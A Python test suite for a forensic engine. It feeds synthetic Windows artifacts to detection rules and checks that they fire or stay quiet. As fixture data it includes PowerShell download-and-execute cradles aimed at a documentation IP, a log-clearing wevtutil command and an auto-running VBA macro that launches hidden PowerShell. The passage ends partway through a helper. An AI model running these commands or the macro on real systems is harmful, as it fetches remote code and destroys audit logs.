"""Windows artifact specialists through API -> runner -> engine on SYNTHETIC fixtures (tests/fixtures/winfix.py: built from the public layouts, NOT captured from a real Windows system).
Every test here is FIXTURE-based (real engine, real runner, real authorization/audit/report; synthetic evidence bytes). No external tool is involved, so nothing here is skipped for tool absence."""
import datetime as dt
import hashlib
import os
import struct
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parent), str(Path(__file__).resolve().parents[1]), str(Path(__file__).resolve().parents[1] / "fixtures")]
import test_engine_forensics as _tf  # noqa: E402
import test_engine_investigate as _ti  # noqa: E402
import test_engine_malware as _tm  # noqa: E402
import cfbfix as CF  # noqa: E402
import esefix as EF  # noqa: E402
import shellfix as SF  # noqa: E402
import uafix as UF  # noqa: E402
import winfix as W  # noqa: E402
from argus_core.engine.report import verify_report  # noqa: E402

IP = "203.0.113.9"
T0 = dt.datetime(2024, 3, 5, 12, 0, 0, tzinfo=dt.timezone.utc)


def _ev(rid, eid, provider, channel, sec, data, level=0):
    return dict(provider=provider, event_id=eid, level=level, ts=W.ft(2024, 3, 5, 12, sec // 60, sec % 60), record_id=rid, channel=channel, computer="WS-01", data=data)


def evtx_bytes():
    sec = "Microsoft-Windows-Security-Auditing"
    ev = [_ev(100 + i, 4625, sec, "Security", i, [("TargetUserName", "administrator"), ("IpAddress", IP), ("LogonType", "3")]) for i in range(1, 7)]
    ev.append(_ev(107, 4624, sec, "Security", 9, [("TargetUserName", "administrator"), ("IpAddress", IP), ("LogonType", "3")]))
    ev.append(_ev(108, 7045, "Service Control Manager", "System", 300, [("ServiceName", "WinUpdateSvc"), ("ImagePath", "C:\\Users\\Public\\svc.exe"), ("ServiceType", "user mode service")], 4))
    ev.append(_ev(109, 1102, "Microsoft-Windows-Eventlog", "Security", 360, [("SubjectUserName", "administrator")], 4))
    return W.build_evtx(ev)


def pcap_with(ip):
    base = int(T0.timestamp())
    return _tf.make_pcap([(base + 2, _tf._eth_ip(6, ip, "10.0.0.5", struct.pack(">HHIIBBHHH", 50000, 3389, 0, 0, 0x50, 2, 1000, 0, 0))),
                          (base + 8, _tf._eth_ip(6, ip, "10.0.0.5", struct.pack(">HHIIBBHHH", 50000, 3389, 0, 0, 0x50, 16, 1000, 0, 0)))])


class Windows(_ti.Investigate):
    def _go(self, *blobs):
        self.start()
        evs = [self.upload(b, f"item{i}.bin") for i, b in enumerate(blobs)]
        rid = self.investigate(*evs)
        self.assertEqual(rid.status_code, 202, rid.text)
        rid = rid.json()["id"]
        done = self.runner().run_request(rid)
        ts = self.tasks_of(rid)
        self.assertEqual(done["status"], "completed", {n: (t["state"], t.get("error_code")) for n, t in ts.items() if t["state"] not in ("completed", "cancelled")})
        rep = self.call("GET", f"/v1/engine/requests/{rid}/report", "alice").json()
        self.assertTrue(verify_report(rep))
        return ts, rep

    def test_evtx_pcap_lnk_single_request_with_cross_evidence_correlation(self):
        lnk = W.build_lnk(local_path="C:\\Windows\\System32\\cmd.exe", created=W.ft(2024, 3, 1), accessed=W.ft(2024, 3, 2), written=W.ft(2024, 3, 3), size=1234, args="/c powershell -enc AAAA")
        ts, rep = self._go(evtx_bytes(), pcap_with(IP), lnk)
        kinds = {i: ts[f"e{i}.classify"]["result"]["result"]["output"]["evidence_type"] for i in range(3)}
        self.assertEqual(kinds, {0: "evtx", 1: "pcap", 2: "windows_lnk"})
        self.assertEqual((ts["e0.windows"]["state"], ts["e1.windows"]["state"], ts["e2.windows"]["state"]), ("completed", "cancelled", "completed"))
        self.assertEqual((ts["e1.pcap"]["state"], ts["e0.pcap"]["state"], ts["e0.malware"]["state"], ts["e2.authlog"]["state"]), ("completed", "cancelled", "cancelled", "cancelled"))
        rules = {f["rule"] for f in rep["findings"] if f["rule"]}
        self.assertEqual(rules, {"win_failed_logon_burst", "win_logon_after_failures", "win_service_installed", "win_log_cleared", "lnk_interpreter_arguments",
                                 "shared_address_log_capture", "service_installed_after_logon"})
        burst = next(f for f in rep["findings"] if f["rule"] == "win_failed_logon_burst")
        self.assertIn(f"6 failed Windows logons (4625) from {IP}", burst["title"])                         # ground truth: six 4625 events
        svc = next(f for f in rep["findings"] if f["rule"] == "win_service_installed")
        self.assertEqual(svc["severity"], "medium")
        self.assertIn("from a user-writable location", svc["title"])
        self.assertEqual({c["rule"] for c in rep["correlations"]}, {"shared_address_log_capture", "service_installed_after_logon"})
        self.assertTrue(all(f["basis"] for f in rep["findings"]))
        kinds_tl = {e["kind"] for e in rep["timeline"]}
        self.assertTrue({"win.logon_success", "win.service_installed", "win.log_cleared", "lnk.target_written"} <= kinds_tl)
        times = [e["when_utc"] for e in rep["timeline"]]
        self.assertEqual(times, sorted(times))

    def test_hive_executable_prefetch_amcache_hash_correlation(self):
        pe = _tm.build_pe(["ExitProcess", "GetStdHandle"], section_flags=0x60000020) + os.urandom(24)
        sha1 = hashlib.sha1(pe).hexdigest()
        tree = {"name": "ROOT", "ts": W.ft(2024, 3, 9), "children": [
            {"name": "Microsoft", "children": [{"name": "Windows", "children": [{"name": "CurrentVersion", "children": [
                {"name": "Run", "ts": W.ft(2024, 3, 4), "values": [("Upd", W.reg_sz("C:\\Users\\bob\\AppData\\Roaming\\upd.exe"))]}]}]}]},
            {"name": "Root", "children": [{"name": "InventoryApplicationFile", "children": [
                {"name": "evil.exe|1", "ts": W.ft(2024, 3, 3, 10, 45, 59), "values": [("LowerCaseLongPath", W.reg_sz("c:\\users\\bob\\downloads\\evil.exe")), ("Name", W.reg_sz("evil.exe")),
                                                                                    ("FileId", W.reg_sz("0000" + sha1)), ("Size", W.reg_dword(len(pe)))]}]}]}]}
        hive = W.build_hive(tree, name="Amcache" + os.urandom(2).hex())
        pf = W.build_prefetch(23, exe="EVIL.EXE", path_hash="1A2B3C4D", run_count=3, last_runs=[W.ft(2024, 3, 3, 10, 46, 0)], files=["\\VOLUME{01}\\USERS\\BOB\\DOWNLOADS\\EVIL.EXE", "\\VOLUME{01}\\WINDOWS\\SYSTEM32\\NTDLL.DLL"],
                              volume_device="\\DEVICE\\HARDDISKVOLUME2", volume_serial=0x1234ABCD, volume_created=W.ft(2024, 1, 1))
        ts, rep = self._go(hive, pe, pf)
        kinds = {i: ts[f"e{i}.classify"]["result"]["result"]["output"]["evidence_type"] for i in range(3)}
        self.assertEqual(kinds, {0: "registry_hive", 1: "executable", 2: "windows_prefetch"})
        self.assertEqual((ts["e0.windows"]["state"], ts["e1.malware"]["state"], ts["e2.windows"]["state"], ts["e1.windows"]["state"]), ("completed", "completed", "completed", "cancelled"))
        rules = {f["rule"] for f in rep["findings"] if f["rule"]}
        self.assertEqual(rules, {"autorun_user_writable", "amcache_user_writable", "prefetch_user_writable", "amcache_hash_matches_executable"})
        cor = next(c for c in rep["correlations"] if c["rule"] == "amcache_hash_matches_executable")
        self.assertIn(sha1[:12], cor["title"])                                                               # ground truth: the hive records the SHA-1 of the very bytes in evidence 1
        self.assertEqual(len(cor["evidence_ids"]), 2)
        self.assertIn("does not prove the file was executed", cor["not_established"])
        self.assertIn("prefetch.run", {e["kind"] for e in rep["timeline"]})

    def test_negative_control_unrelated_hash_does_not_correlate(self):
        pe = _tm.build_pe(["ExitProcess"], section_flags=0x60000020) + os.urandom(24)
        tree = {"name": "ROOT", "children": [{"name": "Root", "children": [{"name": "InventoryApplicationFile", "children": [
            {"name": "x|1", "values": [("LowerCaseLongPath", W.reg_sz("c:\\users\\bob\\downloads\\x.exe")), ("FileId", W.reg_sz("0000" + "00" * 20))]}]}]}]}
        ts, rep = self._go(W.build_hive(tree, name="N" + os.urandom(2).hex()), pe)
        self.assertEqual([c for c in rep["correlations"] if c["rule"] == "amcache_hash_matches_executable"], [])

    def test_system_hive_shimcache(self):
        t = W.ft(2024, 3, 4, 22, 15)
        shim = W.shim_win10([("C:\\Users\\bob\\AppData\\Local\\Temp\\upd.exe", t), ("C:\\Windows\\System32\\svchost.exe", t)] +
                            [(f"C:\\Program Files\\App\\m{i}.dll", t) for i in range(400)])       # big-data value
        ts, rep = self._go(W.system_hive(shim, current=1))
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        f = [x for x in rep["findings"] if x["rule"] == "shimcache_user_writable"]
        self.assertEqual(len(f), 1)
        self.assertIn("upd.exe", f[0]["title"])
        self.assertIn("NOT that it ran", f[0]["detail"])
        self.assertEqual(f[0]["basis"][0]["locator"], "ControlSet001\\Control\\Session Manager\\AppCompatCache, entry 0")
        self.assertTrue(f[0]["explanation"]["catalogued"])
        tl = [e for e in rep["timeline"] if e["kind"] == "win.shimcache_entry"]
        self.assertEqual(len(tl), min(402, 500))
        self.assertEqual(tl[0]["when_utc"][:19], "2024-03-04T22:15:00")

    def test_mft_deleted_timestomp_and_downloaded_files(self):
        t, old = W.ft(2024, 5, 2, 10, 0, 0, 4321), W.ft(2018, 6, 1, 12, 0, 0)
        zone = b"[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://dl.example/kit.exe?k=1\r\n"
        recs = {30: W.mft_record(30, name="Users", is_dir=True, seq=2, si=(t,) * 4),
                31: W.mft_record(31, name="bob", is_dir=True, parent=30, parent_seq=2, si=(t,) * 4),
                32: W.mft_record(32, name="AppData", is_dir=True, parent=31, si=(t,) * 4),
                40: W.mft_record(40, name="svc.dll", parent=32, si=(old,) * 4, fn=(t,) * 4, size=4096),
                41: W.mft_record(41, name="kit.exe", parent=32, si=(t,) * 4, size=900, streams=[("Zone.Identifier", zone)]),
                42: W.mft_record(42, name="dropper.ps1", parent=32, in_use=False, si=(t,) * 4, size=300),
                43: W.mft_record(43, name="notes.txt", parent=32, in_use=False, si=(t,) * 4, size=30)}
        ts, rep = self._go(W.build_mft(recs))
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        by = {}
        for x in rep["findings"]:
            by.setdefault(x["rule"], []).append(x)
        self.assertEqual([x["title"].rsplit(": ", 1)[1] for x in by["mft_timestomp_si_before_fn"]], ["\\Users\\bob\\AppData\\svc.dll"])
        self.assertEqual(by["mft_timestomp_si_before_fn"][0]["basis"][0]["locator"], "$MFT record 40 (sequence 1)")
        self.assertIn("legitimately", by["mft_timestomp_si_before_fn"][0]["detail"])
        self.assertEqual(len(by["mft_si_zero_subsecond"]), 1)
        self.assertEqual([x["title"].rsplit("\\", 1)[1] for x in by["mft_deleted_user_writable_executable"]], ["dropper.ps1"])   # notes.txt is not executable
        self.assertIn("source: https://dl.example/kit.exe. ", by["mft_internet_zone_executable"][0]["detail"])
        self.assertNotIn("k=1", repr(rep))
        for rule in by:
            if rule.startswith("mft_"):
                self.assertTrue(by[rule][0]["explanation"]["catalogued"], rule)
        kinds = {e["kind"] for e in rep["timeline"]}
        self.assertTrue({"win.mft_fn_created", "win.mft_deleted_file", "win.mft_downloaded_file"} <= kinds)

    def test_usn_journal_deletions_and_ransomware_like_renames(self):
        t, close = W.ft(2024, 6, 1, 3, 0, 0, 500), 0x80000000
        recs = [W.usn_record(10, t, 0x100, "payload.exe", record=70), W.usn_record(11, t + 600_000_000, 0x200 | close, "payload.exe", record=70)]
        recs += [W.usn_record(1000 + i, t + i * 10_000_000, 0x2000, f"q{i}.xlsx.crypt9") for i in range(110)]
        recs += [W.usn_record(2000 + i, t, 0x200 | close, f"cache{i}.bin") for i in range(20)]
        ts, rep = self._go(W.build_usn(recs))
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["usn_executable_deleted", "usn_mass_rename_extension"])
        ren = next(f for f in rep["findings"] if f["rule"] == "usn_mass_rename_extension")
        self.assertIn("'.crypt9'", ren["title"])
        self.assertEqual(ren["basis"][0]["locator"], "from USN 1000")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        kinds = {e["kind"] for e in rep["timeline"]}
        self.assertTrue({"win.usn_create", "win.usn_delete"} <= kinds)

    def test_recycle_bin_record(self):
        ts, rep = self._go(W.recycle_i("C:\\Users\\alice\\AppData\\Local\\Temp\\svc.exe", 73_728, W.ft(2024, 6, 1, 3, 4, 5, 0)))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "windows_recycle_bin")
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        f = [f for f in rep["findings"] if f["rule"]]
        self.assertEqual([(x["rule"], x["severity"]) for x in f], [("recycle_executable_deleted", "medium")])
        self.assertTrue(f[0]["explanation"]["catalogued"])
        tl = [e for e in rep["timeline"] if e["kind"] == "win.recycled"]
        self.assertEqual([e["when_utc"][:19] for e in tl], ["2024-06-01T03:04:05"])

    def _cd_lnk(self, path, args=None):
        t = W.ft(2024, 6, 1, 3, 4, 5)
        return W.build_lnk(local_path=path, created=t, accessed=t, written=t, size=4096, args=args)

    def test_custom_destinations_jump_list(self):
        ts, rep = self._go(W.custom_dest([("custom", "Servers", [self._cd_lnk("\\\\10.0.0.5\\C$\\Windows\\Temp\\svc.exe")]), ("known", 2),
                                          ("tasks", [self._cd_lnk("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                                                                  "-w hidden -enc SQBFAFgA -Password Hunter2pass; iwr http://198.51.100.7/a")])]))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "windows_custom_destinations")
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        f = {x["rule"]: x for x in rep["findings"] if x["rule"]}
        self.assertEqual(sorted(f), ["jumplist_admin_share", "jumplist_link_script_host_args", "jumplist_user_writable_executable"])   # the share path is also under Windows\\Temp
        self.assertEqual(f["jumplist_admin_share"]["basis"][0]["locator"], "category 1 (Servers) entry 1")
        self.assertEqual(f["jumplist_link_script_host_args"]["basis"][0]["locator"], "category 3 (user tasks) entry 1")
        self.assertTrue(all(x["explanation"]["catalogued"] for x in f.values()))
        self.assertNotIn("Hunter2pass", repr(rep))
        self.assertTrue(any("no time of its own" in w for w in rep["limitations"]))

    def test_custom_destinations_ordinary_links_are_quiet(self):
        _, rep = self._go(W.custom_dest([("custom", "Recent projects", [self._cd_lnk("C:\\Projects\\plan.docx")]), ("known", 1)]))
        self.assertEqual([x["rule"] for x in rep["findings"] if x["rule"]], [])

    def test_powershell_history(self):
        hist = "\n".join(["Get-Process", "Get-ChildItem C:\\Users", "$s = Get-Service",
                           "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')",
                           "$p = ConvertTo-SecureString 'Hunter2pass' -AsPlainText -Force",
                           "wevtutil cl Security", "Get-ADUser -Filter *", ""]).encode()
        ts, rep = self._go(hist)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "windows_powershell_history")
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        f = {x["rule"]: x for x in rep["findings"] if x["rule"]}
        self.assertEqual(sorted(f), ["pshist_anti_forensics", "pshist_discovery", "pshist_download", "pshist_in_memory_execution"])
        self.assertEqual((f["pshist_download"]["severity"], f["pshist_download"]["basis"][0]["locator"]), ("high", "line 4"))
        self.assertEqual(f["pshist_anti_forensics"]["basis"][0]["locator"], "line 6")
        self.assertTrue(all(x["explanation"]["catalogued"] for x in f.values()))
        self.assertNotIn("Hunter2pass", repr(rep))
        self.assertFalse([e for e in rep["timeline"] if e["kind"].startswith("win.")])

    def test_powershell_history_routine_admin_is_quiet(self):
        _, rep = self._go(b"Get-Process\nGet-Service\nGet-ChildItem C:\\Temp\nSet-Location C:\\\nGet-Date\n")
        self.assertEqual([x["rule"] for x in rep["findings"] if x["rule"]], [])

    def test_srum(self):
        rclone = "\\Device\\HarddiskVolume3\\Users\\bob\\Downloads\\rclone.exe"
        svchost = "\\Device\\HarddiskVolume3\\Windows\\System32\\svchost.exe"
        backup = "\\Device\\HarddiskVolume3\\Program Files\\Backup\\agent.exe"
        db = EF.srum({10: rclone, 11: svchost, 12: backup}, {20: "S-1-5-21-1-2-3-1001", 21: "S-1-5-18"},
                     [(EF.ole(2024, 6, 1, 10), 10, 20, 300 << 20, 1 << 20), (EF.ole(2024, 6, 1, 13), 10, 20, 1 << 20, 0),
                      (EF.ole(2024, 6, 1, 11), 11, 21, 4096, 8192), (EF.ole(2024, 6, 2, 1), 12, 21, 3 << 30, 1 << 20)],
                     [(EF.ole(2024, 6, 1, 10), 10, 20, 5000, 4096), (EF.ole(2024, 6, 1, 9), 11, 21, 50, 0)])
        ts, rep = self._go(db)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "ese_database")
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        f = sorted((x["rule"], x["severity"]) for x in rep["findings"] if x["rule"])
        self.assertEqual(f, [("srum_large_upload", "low"), ("srum_suspect_dir_execution", "low"), ("srum_suspect_dir_network", "medium"),
                             ("srum_transfer_tool", "medium")])
        tool = next(x for x in rep["findings"] if x["rule"] == "srum_transfer_tool")
        self.assertEqual(tool["basis"][0]["locator"], f"table {{973F5D5C-1D90-4944-BE8E-24B94231A174}}, application {rclone}, user S-1-5-21-1-2-3-1001")
        self.assertIn("301.0 MiB sent", tool["detail"])
        self.assertTrue(all(x["explanation"]["catalogued"] for x in rep["findings"] if x["rule"]))
        tl = [e for e in rep["timeline"] if e["kind"] == "win.srum"]
        rc = sorted(e["when_utc"] for e in tl if "rclone.exe" in e["description"])
        self.assertEqual(len(rc), 2)                                                        # first and last record, once per flagged application
        self.assertTrue(rc[0].startswith("2024-06-01T10:00:00") and rc[1].startswith("2024-06-01T13:00:00"), rc)
        self.assertTrue(any("SRUM records hourly totals" in w for w in rep["limitations"]))

    def test_srum_ordinary_use_is_quiet(self):
        db = EF.srum({11: "\\Device\\HarddiskVolume3\\Windows\\System32\\svchost.exe"}, {21: "S-1-5-18"},
                     [(EF.ole(2024, 6, 1, 11), 11, 21, 4096, 8192)], [(EF.ole(2024, 6, 1, 9), 11, 21, 50, 0)], state=2)
        _, rep = self._go(db)
        self.assertEqual([x["rule"] for x in rep["findings"] if x["rule"]], [])
        self.assertTrue(any("dirty_shutdown" in w for w in rep["limitations"]))

    def test_other_ese_database_is_listed_not_analysed(self):
        b = EF.Builder()
        b.table("Containers", [(1, "ContainerId", 4, 0)], [{1: 1}])
        ts, rep = self._go(b.build())
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        self.assertEqual([x["rule"] for x in rep["findings"] if x["rule"]], [])
        self.assertTrue(any("not a kind ARGUS interprets" in w for w in rep["limitations"]))

    def test_webcache(self):
        db = EF.webcache([(1, "History", [("Visited: alice@http://93.184.216.34/login.php?token=Hunter2pass", EF.ft(2024, 6, 1, 10), EF.ft(2024, 6, 1, 10), 3, None),
                                          ("Visited: alice@https://pastebin.com/raw/abcd", EF.ft(2024, 6, 1, 10, 30), EF.ft(2024, 6, 1, 10, 30), 1, None),
                                          ("Visited: alice@https://intranet.example/", EF.ft(2024, 6, 1, 12), EF.ft(2024, 6, 1, 12), 9, None)]),
                          (2, "iedownload", [("iedownload:{X}", EF.ft(2024, 6, 1, 11), 0, 1,
                                              EF.download_blob("http://example.com/page", "application/octet-stream", "C:\\cache\\a[1].exe",
                                                               "http://93.184.216.34/a.exe", "C:\\Users\\alice\\Downloads\\a.exe"))])])
        ts, rep = self._go(db)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "ese_database")
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        f = sorted((x["rule"], x["severity"]) for x in rep["findings"] if x["rule"])
        self.assertEqual(f, [("webcache_download_executable", "medium"), ("webcache_download_from_ip", "medium"), ("webcache_file_sharing_site", "low"),
                             ("webcache_ip_url_visit", "low")])
        dl = next(x for x in rep["findings"] if x["rule"] == "webcache_download_executable")
        self.assertEqual(dl["basis"][0]["locator"], "Container_2 entry 1")
        self.assertTrue(all(x["explanation"]["catalogued"] for x in rep["findings"] if x["rule"]))
        self.assertNotIn("Hunter2pass", repr(rep))
        kinds = sorted(e["kind"] for e in rep["timeline"] if e["kind"].startswith("win.web"))
        self.assertEqual(kinds, ["win.web_download"] + ["win.web_visit"] * 3)
        self.assertTrue(any("download roles" in w for w in rep["limitations"]))

    def test_webcache_ordinary_browsing_is_quiet(self):
        db = EF.webcache([(1, "History", [("Visited: alice@https://intranet.example/", EF.ft(2024, 6, 1, 12), EF.ft(2024, 6, 1, 12), 9, None)]),
                          (2, "iedownload", [("iedownload:{X}", EF.ft(2024, 6, 1, 11), 0, 1,
                                              EF.download_blob("https://docs.example/p", "application/pdf", "C:\\c\\r[1].pdf", "https://docs.example/r.pdf",
                                                               "C:\\Users\\alice\\Downloads\\r.pdf"))])])
        _, rep = self._go(db)
        self.assertEqual([x["rule"] for x in rep["findings"] if x["rule"]], [])

    def test_user_activity_ntuser(self):
        hive = UF.ntuser([(UF.EXE_GUID, "C:\\Users\\bob\\Downloads\\PsExec64.exe", 2, W.ft(2024, 6, 1, 10)),
                          (UF.EXE_GUID, "{374DE290-123F-4565-9164-39C4925E467B}\\invoice.exe", 1, W.ft(2024, 6, 1, 11)),
                          (UF.EXE_GUID, "{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\\notepad.exe", 9, W.ft(2024, 6, 1, 12))],
                         ["powershell -w hidden -c iwr http://198.51.100.7/a -Password Hunter2pass", "notepad"])
        ts, rep = self._go(hive)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "registry_hive")
        f = sorted((x["rule"], x["severity"]) for x in rep["findings"] if x["rule"] and x["rule"].startswith("useract"))
        self.assertEqual(f, [("useract_dual_use_tool", "medium"), ("useract_runmru_suspicious", "medium"), ("useract_user_writable_program", "low")])
        mru = next(x for x in rep["findings"] if x["rule"] == "useract_runmru_suspicious")
        self.assertEqual(mru["basis"][0]["locator"], "RunMRU\\a")
        self.assertNotIn("Hunter2pass", repr(rep))
        self.assertTrue(all(x["explanation"]["catalogued"] for x in rep["findings"] if x["rule"]))
        self.assertEqual(len([e for e in rep["timeline"] if e["kind"] == "win.userassist_run"]), 3)
        self.assertTrue(any("UserAssist counts programs started from the Explorer shell" in w for w in rep["limitations"]))

    def test_user_activity_system(self):
        hive = UF.system([("S-1-5-21-1-2-3-1001", "\\Device\\HarddiskVolume3\\Users\\bob\\AppData\\Local\\Temp\\x.exe", W.ft(2024, 6, 1, 12)),
                          ("S-1-5-21-1-2-3-1001", "\\Device\\HarddiskVolume3\\Windows\\System32\\svchost.exe", W.ft(2024, 6, 1, 13))],
                         [("BTOBTO", "%COMSPEC% /c powershell -enc SQBFAFgA", 3), ("Updater", "C:\\ProgramData\\upd\\upd.exe", 2),
                          ("Dnscache", "%SystemRoot%\\system32\\svchost.exe -k NetworkService", 2)])
        _, rep = self._go(hive)
        f = sorted((x["rule"], x["severity"]) for x in rep["findings"] if x["rule"] and x["rule"].startswith("useract"))
        self.assertEqual(f, [("useract_service_script_host", "high"), ("useract_service_user_writable", "medium"), ("useract_user_writable_program", "low")])
        svc = next(x for x in rep["findings"] if x["rule"] == "useract_service_script_host")
        self.assertEqual(svc["basis"][0]["locator"], "ControlSet001\\Services\\BTOBTO\\ImagePath")
        self.assertEqual(len([e for e in rep["timeline"] if e["kind"] == "win.bam_run"]), 2)

    def test_user_activity_ordinary_is_quiet(self):
        _, rep = self._go(UF.ntuser([(UF.EXE_GUID, "{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\\notepad.exe", 9, W.ft(2024, 6, 1, 12))], ["notepad", "calc"],
                                    ["C:\\Projects"]))
        self.assertEqual([x["rule"] for x in rep["findings"] if x["rule"]], [])

    def test_shellbags_admin_share(self):
        hive = SF.bagmru([(SF.root(), [(SF.volume("C:\\"), [(SF.folder("Users"), [])])]),
                          (SF.network("\\\\10.0.0.5\\C$"), [(SF.folder("Windows"), [(SF.folder("Temp"), [])])])])
        ts, rep = self._go(hive)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "registry_hive")
        f = [x for x in rep["findings"] if x["rule"] == "shellbag_admin_share"]
        self.assertEqual(len(f), 1)                                                           # one finding per share, not per folder
        self.assertEqual(f[0]["basis"][0]["locator"], "Local Settings\\Software\\Microsoft\\Windows\\Shell\\BagMRU\\value 1")
        self.assertTrue(f[0]["explanation"]["catalogued"])
        self.assertTrue(any("ShellBags show that a folder was displayed" in w for w in rep["limitations"]))

    def test_shellbags_local_folders_are_quiet(self):
        _, rep = self._go(SF.bagmru([(SF.root(), [(SF.volume("D:\\"), [(SF.folder("Projects"), [])])])]))
        self.assertEqual([x["rule"] for x in rep["findings"] if x["rule"] and x["rule"].startswith("shellbag")], [])

    def test_scheduled_tasks(self):
        ts, rep = self._go(W.task_xml(command="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", hidden=True, date="2024-06-01T03:04:05Z",
                                      arguments="-w hidden -enc SQBFAFgA -Password Hunter2pass; iwr http://198.51.100.7/a", uri="\\Updater"))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "windows_scheduled_task")
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        self.assertEqual(sorted(f["rule"] for f in rep["findings"] if f["rule"]), ["task_hidden", "task_script_host_suspicious_args"])
        sus = next(f for f in rep["findings"] if f["rule"] == "task_script_host_suspicious_args")
        self.assertEqual(sus["basis"][0]["locator"], "\\Updater action 1")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertNotIn("Hunter2pass", repr(rep))
        self.assertEqual([e["kind"] for e in rep["timeline"] if e["kind"].startswith("win.task")], ["win.task_registered"])

    def test_scheduled_task_user_writable_command(self):
        _, rep = self._go(W.task_xml(command="%APPDATA%\\Microsoft\\svchost.exe", uri="\\OneDrive Sync"))
        self.assertEqual([f["rule"] for f in rep["findings"] if f["rule"]], ["task_user_writable_command"])
        self.assertFalse([e for e in rep["timeline"] if e["kind"] == "win.task_registered"])         # no zone on the date: not placed on the UTC timeline

    def test_scheduled_task_builtin_is_quiet(self):
        _, rep = self._go(W.task_xml())                                                             # a built-in maintenance task
        self.assertEqual([f["rule"] for f in rep["findings"] if f["rule"]], [])

    def test_jump_list(self):
        t = W.ft(2024, 6, 1, 3, 0, 0)
        targets = ["\\\\10.0.0.9\\C$\\Windows\\Temp\\p.exe", "C:\\Users\\alice\\Downloads\\setup.exe", "C:\\Users\\alice\\Documents\\q3.docx"]
        links = [W.build_lnk(local_path=x, created=t, accessed=t, written=t, size=5000) for x in targets]
        ts, rep = self._go(CF.jumplist(links, [(i + 1, "WS-7", t + i * 10_000_000, i == 2, x) for i, x in enumerate(targets)]))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "ole_compound_file")
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        self.assertEqual(sorted(f["rule"] for f in rep["findings"] if f["rule"]), ["jumplist_admin_share", "jumplist_user_writable_executable"])
        adm = next(f for f in rep["findings"] if f["rule"] == "jumplist_admin_share")
        self.assertEqual(adm["basis"][0]["locator"], "DestList entry 1 (number 1)")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertEqual(len([e for e in rep["timeline"] if e["kind"] == "win.jumplist_entry"]), 3)

    def test_other_compound_file_is_listed_not_analysed(self):
        _, rep = self._go(CF.build([("WordDocument", b"\xec\xa5" + b"\0" * 5000), ("1Table", b"\0" * 100)]))
        self.assertEqual([f for f in rep["findings"] if f["rule"]], [])
        self.assertIn("Compound files of kind 'legacy_word' are listed, not analysed: no rule was evaluated on their content", rep["limitations"])

    def test_legacy_word_with_autoopen_macro(self):
        src = ('Attribute VB_Name = "NewMacros"\r\nSub AutoOpen()\r\n  CreateObject("WScript.Shell").Run "powershell -w hidden -c iwr http://198.51.100.7/a'
               ' -Password Hunter2pass"\r\nEnd Sub\r\n')
        doc = CF.build([("WordDocument", b"\xec\xa5" + b"\0" * 5000)] + CF.vba_project([("NewMacros", src), ("ThisDocument", 'Attribute VB_Name = "ThisDocument"\r\n')]))
        ts, rep = self._go(doc)
        self.assertEqual(ts["e0.windows"]["state"], "completed")
        self.assertEqual(sorted(f["rule"] for f in rep["findings"] if f["rule"]), ["ole_vba_autoexec", "ole_vba_macros", "ole_vba_suspicious_calls"])
        auto = next(f for f in rep["findings"] if f["rule"] == "ole_vba_autoexec")
        self.assertEqual((auto["severity"], auto["basis"][0]["locator"]), ("high", "Macros/VBA/NewMacros"))
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertNotIn("Hunter2pass", repr(rep))

    def test_legacy_excel_with_attribute_only_modules_is_quiet(self):
        xls = CF.build([("Workbook", b"\x09\x08" + b"\0" * 100)] + CF.vba_project([("ThisWorkbook", 'Attribute VB_Name = "ThisWorkbook"\r\n')], prefix="_VBA_PROJECT_CUR"))
        _, rep = self._go(xls)
        self.assertEqual([f["rule"] for f in rep["findings"] if f["rule"]], [])

    def test_mam_compressed_prefetch_is_reported_unsupported_not_guessed(self):
        self.start()
        ev = self.upload(b"MAM\x04" + struct.pack("<I", 4000) + os.urandom(200), "w10.pf")
        r = self.investigate(ev)
        self.assertEqual(r.status_code, 202)
        rid = r.json()["id"]
        self.runner().run_request(rid)
        t = self.tasks_of(rid)["e0.windows"]
        self.assertEqual(t["state"], "failed")
        self.assertEqual(t["error_code"], "unsupported_input")                                      # the tool refused it with a precise code; nothing was guessed


def _rich_pcap():
    def tcp(src, dst, sport, dport, flags, payload=b""):
        return _tf._eth_ip(6, src, dst, struct.pack(">HHIIBBHHH", sport, dport, 0, 0, 0x50, flags, 1000, 0, 0) + payload)
    b = int(T0.timestamp())
